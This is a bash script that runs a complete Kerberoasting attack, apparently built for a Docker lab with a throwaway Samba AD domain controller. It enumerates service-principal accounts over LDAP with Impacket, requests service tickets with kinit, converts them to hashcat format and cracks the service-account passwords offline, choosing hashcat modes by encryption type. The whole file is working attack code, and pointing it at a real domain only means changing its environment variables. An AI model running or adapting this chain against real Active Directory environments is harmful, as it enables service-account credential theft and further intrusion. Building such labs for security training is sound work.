#!/bin/bash
# Full Kerberoasting chain against the throwaway Samba AD DC:
#   1. LDAP enumeration of accounts with SPNs
#   2. TGS requests -> offline crackable hashes
#   3. Offline crack with hashcat
set -euo pipefail

DC_IP="${DC_IP:-172.28.0.10}"
DOMAIN="${DOMAIN:-LAB.LOCAL}"
DOMAIN_USER="${DOMAIN_USER:-alice}"
USER_PASS="${USER_PASS:-Welcome123!}"

OUT=/work/out
HASHES="$OUT/kerberoast.txt"
CRACKED="$OUT/cracked.txt"
WORDLIST=/work/wordlist.txt

mkdir -p "$OUT"
: >"$OUT/spns.txt"

log() { printf '\n[attacker] %s\n' "$*"; }

wait_for_dc() {
    log "Waiting for the DC (LDAP 389 / Kerberos 88) at ${DC_IP}..."
    until nc -z "$DC_IP" 389 && nc -z "$DC_IP" 88; do
        sleep 2
    done
    log "DC is up."
}

find_getuserspns() {
    if command -v impacket-GetUserSPNs >/dev/null 2>&1; then
        printf '%s' "impacket-GetUserSPNs"
    elif command -v GetUserSPNs.py >/dev/null 2>&1; then
        printf '%s' "GetUserSPNs.py"
    else
        log "Impacket's GetUserSPNs tool was not found in the image." >&2
        exit 1
    fi
}

enumerate() {
    local tool
    tool=$(find_getuserspns)
    log "Step 1/3 - enumerate accounts with SPNs via LDAP"
    "${tool}" "${DOMAIN}/${DOMAIN_USER}:${USER_PASS}" -dc-ip "$DC_IP" \
        2>&1 | tee "$OUT/spns.txt"
}

request() {
    log "Step 2/3 - request TGS tickets for each SPN"
    # Impacket's TGS-REQ authenticator is rejected by Samba's Heimdal KDC
    # (KRB_AP_ERR_INAPP_CKSUM), so use MIT Kerberos for the ticket request and
    # convert the resulting ccache into hashcat format.
    cp /work/krb5.conf /etc/krb5.conf
    export KRB5CCNAME="FILE:/tmp/krb5cc_0"
    printf '%s\n' "$USER_PASS" | kinit "${DOMAIN_USER}@${DOMAIN}" >/dev/null
    python3 /usr/local/bin/ccache_to_hashcat.py "$OUT/spns.txt" "$HASHES"
    log "Saved $(grep -c '^\$krb5tgs' "$HASHES" || true) ticket(s) to $HASHES"
    head -c 240 "$HASHES" || true
    printf '\n'
}

crack() {
    local etype mode
    etype=$(grep -o '\$krb5tgs\$[0-9]\+' "$HASHES" 2>/dev/null | head -1 | grep -o '[0-9]\+$' || true)
    case "$etype" in
        23) mode=13100 ;;  # RC4 TGS-REP
        18) mode=19700 ;;  # AES256 TGS-REP
        17) mode=19600 ;;  # AES128 TGS-REP
        *)  mode=13100 ;;  # default; README explains how to override
    esac

    log "Step 3/3 - crack offline with hashcat mode $mode (etype ${etype:-unknown})"
    rm -f "$CRACKED"
    # --force is required for the CPU (pocl) OpenCL device inside Docker.
    if hashcat -m "$mode" --force --potfile-disable -o "$CRACKED" \
            "$HASHES" "$WORDLIST"; then
        log "Cracked credentials:"
        cat "$CRACKED"
    else
        log "No crack. Check the wordlist and the hash mode (see README)."
        return 1
    fi
}

case "${1:-all}" in
    wait)    wait_for_dc ;;
    enumerate) wait_for_dc; enumerate ;;
    request)   wait_for_dc; request ;;
    crack)     crack ;;
    all)       wait_for_dc; enumerate; request; crack ;;
    *)         printf 'usage: roast.sh {wait|enumerate|request|crack|all}\n' >&2; exit 2 ;;
esac
